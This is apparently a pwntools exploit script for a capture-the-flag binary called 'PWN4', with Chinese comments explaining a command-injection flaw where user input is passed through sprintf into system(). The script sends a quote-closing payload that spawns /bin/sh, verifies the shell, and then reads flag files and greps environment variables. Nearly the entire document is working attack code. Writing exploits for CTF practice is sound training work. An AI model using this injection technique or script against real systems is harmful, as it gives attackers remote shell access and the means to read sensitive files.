#!/usr/bin/env python3
# PWN4 (BUUCTF 迁移题) — exploit
#
# 漏洞类型: 命令注入 (CWE-78)
#   菜单 "2. echo server" 中:
#       char buf[64]; char s[72];
#       read(0, buf, 0x40);                    // buf 无 NUL 结尾
#       sprintf(s, "echo \"%s\"", buf);        // 把用户输入拼进 shell 命令
#       system(s);                             // 直接 system() 执行
#   用 `"; sh #"` 闭合 echo 的双引号并注入 /bin/sh，即可拿到 shell。
#   因为 system@plt(0x4006e0) 已被程序直接调用，无需 ret2libc/ROP。
#
# 次要发现 (已确认, 非利用路径):
#   - echo server 里 sprintf 把未 NUL 结尾的 buf 当 %s 读, 会越过 buf[64] 读进
#     s[72] 再覆盖栈上 canary (buf->canary 距离 0x88=136B, s->canary 距离 0x48=72B)。
#     实测: 输入 64 个 'A'(无换行) => "*** stack smashing detected ***"。
#     但溢出内容来自 "echo \""+buf 的重叠拷贝, 不可控, 无法构造干净 ROP。
#
# 运行:
#   本地:  python3 exp.py local
#   远程:  python3 exp.py            (使用下方 HOST/PORT, SSL)

from pwn import *
import sys

context(arch='amd64', os='linux', log_level='info')

HOST = "CHANGE_ME"          # 远程靶机域名 (CTF2/wetolink 走 SSL + SNI)
PORT = 9997                 # 远程端口

# 命令注入 payload: 闭合 echo 的引号, 分号注入 /bin/sh, "#" 注释掉 sprintf 追加的尾引号
PAYLOAD = b'"; sh #\x00'


def get_shell(io):
    """菜单 -> echo server -> 注入 -> 返回已 spawn /bin/sh 的会话"""
    io.recvuntil(b"4. Exit")
    io.sendline(b"2")                 # 2. echo server
    io.recvuntil(b"echo items :")
    io.send(PAYLOAD)                  # \x00 让 %s 干净收尾, 不带换行
    return io


def main():
    if len(sys.argv) > 1 and sys.argv[1] == "local":
        io = process("./pwn4")
    else:
        io = remote(HOST, PORT, ssl=True, sni=HOST)

    io = get_shell(io)

    # 验证 shell 可用
    io.sendline(b"id; echo EXP_OK")
    io.recvuntil(b"EXP_OK", timeout=3)

    # 尝试读 flag (本地无真 flag, 远程常见位置)
    io.sendline(b"cat /flag /flag.txt flag flag.txt 2>/dev/null; env | grep -i flag")

    io.interactive()


if __name__ == "__main__":
    main()
